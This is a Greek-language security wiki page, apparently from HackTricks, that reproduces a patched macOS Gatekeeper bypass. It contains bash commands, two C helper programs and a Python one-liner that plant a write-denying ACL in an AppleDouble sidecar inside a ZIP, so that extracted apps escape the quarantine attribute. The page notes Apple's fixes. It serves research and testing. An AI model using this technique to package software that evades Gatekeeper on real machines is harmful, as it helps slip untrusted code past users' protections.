# Αναπαραγωγή παράκαμψης quarantine μέσω AppleDouble ACL

{{#include ../../../../banners/hacktricks-training.md}}

Αυτό το ιστορικό proof of concept αναπαράγει την τεχνική AppleDouble/ACL που χρησιμοποιήθηκε στην έρευνα για την παράκαμψη του Achilles Gatekeeper. Σειριοποιεί ένα ACL, το αποθηκεύει σε ένα συνοδευτικό αρχείο AppleDouble, μετονομάζει το attribute σε `com.apple.acl.text` και ανασυσκευάζει το ZIP.<sup>[[1]](#references)[[2]](#references)</sup>

Η Apple διόρθωσε την παράκαμψη του Gatekeeper στα macOS Ventura 13, Monterey 12.6.2 και Big Sur 11.7.2· η επαναφορά ενός ACL σε έναν σύγχρονο Mac δεν αποδεικνύει ότι λειτουργεί η παράκαμψη του Gatekeeper.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Για τους ελέγχους quarantine και πρώτης εκκίνησης, δείτε το [macOS Gatekeeper](../macos-gatekeeper.md#gatekeeper-bypasses).

## Συμπεριφορά συστήματος αρχείων ACL και AppleDouble

### writeextattr ACL

Αυτό το ACL εμποδίζει την προσθήκη `xattrs` στο αρχείο

```bash
rm -rf /tmp/test*
echo test >/tmp/test
chmod +a "everyone deny write,writeattr,writeextattr,writesecurity,chown" /tmp/test
ls -le /tmp/test
ditto -c -k test test.zip
# Download the zip from the browser and decompress it, the file should be without a quarantine xattr

cd /tmp
echo y | rm test

# Decompress it with ditto
ditto -x -k --rsrc test.zip .
ls -le /tmp/test

# Decompress it with open (if sandboxed decompressed files go to the Downloads folder)
open test.zip
sleep 1
ls -le /tmp/test
```

### **com.apple.acl.text xattr + AppleDouble**

Η μορφή αρχείου **AppleDouble** αντιγράφει ένα αρχείο μαζί με τα ACE του.

Στον [**πηγαίο κώδικα**](https://opensource.apple.com/source/Libc/Libc-391/darwin/copyfile.c.auto.html) μπορείτε να δείτε ότι η αναπαράσταση κειμένου του ACL που αποθηκεύεται στο xattr με όνομα **`com.apple.acl.text`** θα οριστεί ως ACL στο αποσυμπιεσμένο αρχείο. Επομένως, αν συμπιέσετε μια εφαρμογή σε αρχείο zip με μορφή **AppleDouble** και ACL που εμποδίζει την εγγραφή άλλων xattr σε αυτήν... το quarantine xattr δεν ορίζεται στην εφαρμογή:

Για περισσότερες πληροφορίες, ανατρέξτε στην [**αρχική αναφορά**](https://www.microsoft.com/en-us/security/blog/2022/12/19/gatekeepers-achilles-heel-unearthing-a-macos-vulnerability/).<sup>[[1]](#references)</sup>

Για να το αναπαράγουμε, πρέπει πρώτα να πάρουμε τη σωστή συμβολοσειρά ACL:

```bash
# Everything will be happening here
mkdir /tmp/temp_xattrs
cd /tmp/temp_xattrs

# Create a folder and a file with the acls and xattr
mkdir del
mkdir del/test_fold
echo test > del/test_fold/test_file
chmod +a "everyone deny write,writeattr,writeextattr,writesecurity,chown" del/test_fold
chmod +a "everyone deny write,writeattr,writeextattr,writesecurity,chown" del/test_fold/test_file
ditto -c -k del test.zip

# uncomporess to get it back
ditto -x -k --rsrc test.zip .
ls -le test
```

(Σημειώστε ότι, ακόμη κι αν αυτό λειτουργεί, το sandbox γράφει πρώτα το quarantine xattr)

## Κατασκευή και επικύρωση sidecar AppleDouble

```bash
rm -rf /tmp/test*
echo test >/tmp/test
chmod +a "everyone deny write,writeattr,writeextattr,writesecurity,chown" /tmp/test
./get_acls /tmp/test
ACL for /tmp/test:
!#acl 1
group:ABCDEFAB-CDEF-ABCD-EFAB-CDEF0000000C:everyone:12:deny:write,writeattr,writeextattr,writesecurity,chown

ACL in hex: \x21\x23\x61\x63\x6c\x20\x31\x0a\x67\x72\x6f\x75\x70\x3a\x41\x42\x43\x44\x45\x46\x41\x42\x2d\x43\x44\x45\x46\x2d\x41\x42\x43\x44\x2d\x45\x46\x41\x42\x2d\x43\x44\x45\x46\x30\x30\x30\x30\x30\x30\x30\x43\x3a\x65\x76\x65\x72\x79\x6f\x6e\x65\x3a\x31\x32\x3a\x64\x65\x6e\x79\x3a\x77\x72\x69\x74\x65\x2c\x77\x72\x69\x74\x65\x61\x74\x74\x72\x2c\x77\x72\x69\x74\x65\x65\x78\x74\x61\x74\x74\x72\x2c\x77\x72\x69\x74\x65\x73\x65\x63\x75\x72\x69\x74\x79\x2c\x63\x68\x6f\x77\x6e\x0a
```

<details>

<summary>Κώδικας του get_acls</summary>

```c
// clang -o get_acls get_acls.c
#include <stdio.h>
#include <stdlib.h>
#include <sys/acl.h>

int main(int argc, char *argv[]) {
    if (argc != 2) {
        fprintf(stderr, "Usage: %s <filepath>\n", argv[0]);
        return 1;
    }

    const char *filepath = argv[1];
    acl_t acl = acl_get_file(filepath, ACL_TYPE_EXTENDED);
    if (acl == NULL) {
        perror("acl_get_file");
        return 1;
    }

    char *acl_text = acl_to_text(acl, NULL);
    if (acl_text == NULL) {
        perror("acl_to_text");
        acl_free(acl);
        return 1;
    }

    printf("ACL for %s:\n%s\n", filepath, acl_text);

    // Convert acl_text to hexadecimal and print it
    printf("ACL in hex: ");
    for (char *c = acl_text; *c != '\0'; c++) {
        printf("\\x%02x", (unsigned char)*c);
    }
    printf("\n");

    acl_free(acl);
    acl_free(acl_text);
    return 0;
}
```

</details>

```bash
# Add the com.apple.xxx.xxxx extended attribute containing the ACL
mkdir start
mkdir start/protected
./set_xattr start/protected
echo something > start/protected/something
```

<details>

<summary>Κώδικας του set_xattr</summary>

```c
// gcc -o set_xattr set_xattr.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/xattr.h>
#include <sys/acl.h>


void print_xattrs(const char *filepath) {
    ssize_t buflen = listxattr(filepath, NULL, 0, XATTR_NOFOLLOW);
    if (buflen < 0) {
        perror("listxattr");
        return;
    }

    char *buf = malloc(buflen);
    if (buf == NULL) {
        perror("malloc");
        return;
    }

    buflen = listxattr(filepath, buf, buflen, XATTR_NOFOLLOW);
    if (buflen < 0) {
        perror("listxattr");
        free(buf);
        return;
    }

    printf("All current extended attributes for %s:\n", filepath);
    for (char *name = buf; name < buf + buflen; name += strlen(name) + 1) {
        printf("%s: ", name);
        ssize_t valuelen = getxattr(filepath, name, NULL, 0, 0, XATTR_NOFOLLOW);
        if (valuelen < 0) {
            perror("getxattr");
            continue;
        }

        char *value = malloc(valuelen + 1);
        if (value == NULL) {
            perror("malloc");
            continue;
        }

        valuelen = getxattr(filepath, name, value, valuelen, 0, XATTR_NOFOLLOW);
        if (valuelen < 0) {
            perror("getxattr");
            free(value);
            continue;
        }

        value[valuelen] = '\0';  // Null-terminate the value
        printf("%s\n", value);
        free(value);
    }

    free(buf);
}


int main(int argc, char *argv[]) {
    if (argc != 2) {
        fprintf(stderr, "Usage: %s <filepath>\n", argv[0]);
        return 1;
    }

    const char *hex = "\x21\x23\x61\x63\x6c\x20\x31\x0a\x67\x72\x6f\x75\x70\x3a\x41\x42\x43\x44\x45\x46\x41\x42\x2d\x43\x44\x45\x46\x2d\x41\x42\x43\x44\x2d\x45\x46\x41\x42\x2d\x43\x44\x45\x46\x30\x30\x30\x30\x30\x30\x30\x43\x3a\x65\x76\x65\x72\x79\x6f\x6e\x65\x3a\x31\x32\x3a\x64\x65\x6e\x79\x3a\x77\x72\x69\x74\x65\x2c\x77\x72\x69\x74\x65\x61\x74\x74\x72\x2c\x77\x72\x69\x74\x65\x65\x78\x74\x61\x74\x74\x72\x2c\x77\x72\x69\x74\x65\x73\x65\x63\x75\x72\x69\x74\x79\x2c\x63\x68\x6f\x77\x6e\x0a";
    const char *filepath = argv[1];

    int result = setxattr(filepath, "com.apple.xxx.xxxx", hex, strlen(hex), 0, 0);
    if (result == 0) {
        printf("Extended attribute set successfully.\n\n");
    } else {
        perror("setxattr");
        return 1;
    }

    print_xattrs(filepath);

    return 0;
}
```

</details>

```bash
# Create an AppleDouble file containing the extended attribute
ditto -c -k start protected.zip
rm -rf start
# extract the files
unzip protected.zip
# Replace the extended-attribute name here (ditto would otherwise remove com.apple.acl.text)
python3 -c "with open('._protected', 'rb+') as f: content = f.read().replace(b'com.apple.xxx.xxxx', b'com.apple.acl.text'); f.seek(0); f.write(content); f.truncate()"
# zip everything back together
rm -rf protected.zip
zip -r protected.zip protected ._protected
rm -rf protected
rm ._*
```

```bash
# Check whether the AppleDouble ACL was restored; an ACL is not itself a normal xattr
ditto -x -k --rsrc protected.zip .
ls -lde protected
# A local ditto extraction alone does not test browser/Archive Utility quarantine propagation
xattr -p com.apple.quarantine protected
```



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Microsoft Security Blog — Η αχίλλειος πτέρνα του Gatekeeper: Αποκάλυψη μιας ευπάθειας macOS](https://www.microsoft.com/en-us/security/blog/2022/12/19/gatekeepers-achilles-heel-unearthing-a-macos-vulnerability/)
- [2] [Apple Developer — Συσκευασία λογισμικού Mac για διανομή με `ditto`](https://developer.apple.com/documentation/xcode/packaging-mac-software-for-distribution)
- [3] [Apple Support — Σχετικά με το περιεχόμενο ασφάλειας του macOS Ventura 13](https://support.apple.com/en-ae/102853)
- [4] [Apple Support — Σχετικά με το περιεχόμενο ασφάλειας του macOS Monterey 12.6.2](https://support.apple.com/en-ae/102806)
- [5] [Apple Support — Σχετικά με το περιεχόμενο ασφάλειας του macOS Big Sur 11.7.2](https://support.apple.com/en-us/102785)
{{#include ../../../../banners/hacktricks-training.md}}
